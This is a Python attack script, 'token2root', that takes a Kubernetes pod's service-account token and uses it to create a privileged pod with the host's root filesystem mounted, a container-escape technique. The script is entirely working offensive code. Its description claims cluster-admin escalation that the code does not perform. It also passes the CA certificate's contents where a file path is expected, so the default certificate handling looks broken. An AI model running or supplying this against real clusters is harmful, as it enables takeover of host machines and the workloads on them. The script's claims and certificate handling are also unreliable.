import argparse
import os
import sys
import json
import urllib.request
import urllib.error
import ssl
SA_DEFAULT = "/var/run/secrets/kubernetes.io/serviceaccount"
TOEKN_DEFAULT = f"{SA_DEFAULT}/token"
NAMESPACE_DEFAULT = f"{SA_DEFAULT}/namespace"
CACERT_DEFAULT = f"{SA_DEFAULT}/ca.crt"

parser = argparse.ArgumentParser(

    prog="token2root",
    description="Exploit tool that escalates a Kubernetes Service Account token into cluster-admin access and spawns a privileged pod mounted on the host filesystem."

)

parser.add_argument("--token")
parser.add_argument("--namespace")
parser.add_argument("--cacert")
parser.add_argument("--insecure",action="store_true")
parser.add_argument("--server",default="https://kubernetes.default.svc")

def read_if_exists(file_path):
    if os.path.isfile(file_path):
        with open(file_path,'r') as f:
            return f.read().strip()
    return None

def load_creds(args):

    if args.token:
        token=args.token
    else:
        exists=read_if_exists(TOEKN_DEFAULT)
        if exists:
            token=exists
        else:
            sys.exit("[!] Error: No token found. Provide one with --token or run from inside a Pod.")

    if args.namespace:
        namespace = args.namespace
    else:
        exists=read_if_exists(NAMESPACE_DEFAULT)
        if exists:
            namespace = exists
        else:
            sys.exit("[!] Error: No namespace found. Provide one with --namespace or run from inside a Pod.")
    if args.insecure:
        cacert = None
    else:
        if args.cacert:
            cacert=args.cacert
        else:
            exists=read_if_exists(CACERT_DEFAULT)
            if exists:
                cacert = exists
            else:
                sys.exit("[!] Error: No cacert found. Provide one with --cacert or run from inside a Pod.")

    return token,namespace,cacert

def create_priv_pod(token,namespace,server,cacert):

    pod_name = "escape-pod"
    url = f"{server}/api/v1/namespaces/{namespace}/pods"
    pod_spec = {
        "apiVersion": "v1",
        "kind": "Pod",
        "metadata": {
            "name": pod_name
        },
        "spec": {
            "containers": [
                {
                    "name": "escape-container",
                    "image": "ubuntu",
                    "command": ["sleep", "infinity"],
                    "securityContext": {
                        "privileged": True
                    },
                    "volumeMounts": [
                        {
                            "name": "host-root",
                            "mountPath": "/host"
                        }
                    ]
                }
            ],
            "volumes": [
                {
                    "name": "host-root",
                    "hostPath": {
                        "path": "/"
                    }
                }
            ]
        }
    }
    data = json.dumps(pod_spec).encode("utf-8")
    if cacert:
        ctx = ssl.create_default_context(cafile=cacert)
    else:
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE

    req = urllib.request.Request(url,data=data,headers={"Authorization":f"Bearer {token}","Content-Type":"application/json"},method="POST")  

    try:
        response = urllib.request.urlopen(req, context=ctx)
        print("[+] Pod created successfully!")
        print(response.read().decode())
    except urllib.error.HTTPError as e:
        print(f"[!] HTTP Error {e.code}: {e.reason}")
        print(e.read().decode())  
    except urllib.error.URLError as e:
        print(f"[!] Connection failed: {e.reason}")

args = parser.parse_args()
token,namespace,cacert = load_creds(args)
server=args.server
create_priv_pod(token,namespace,server,cacert)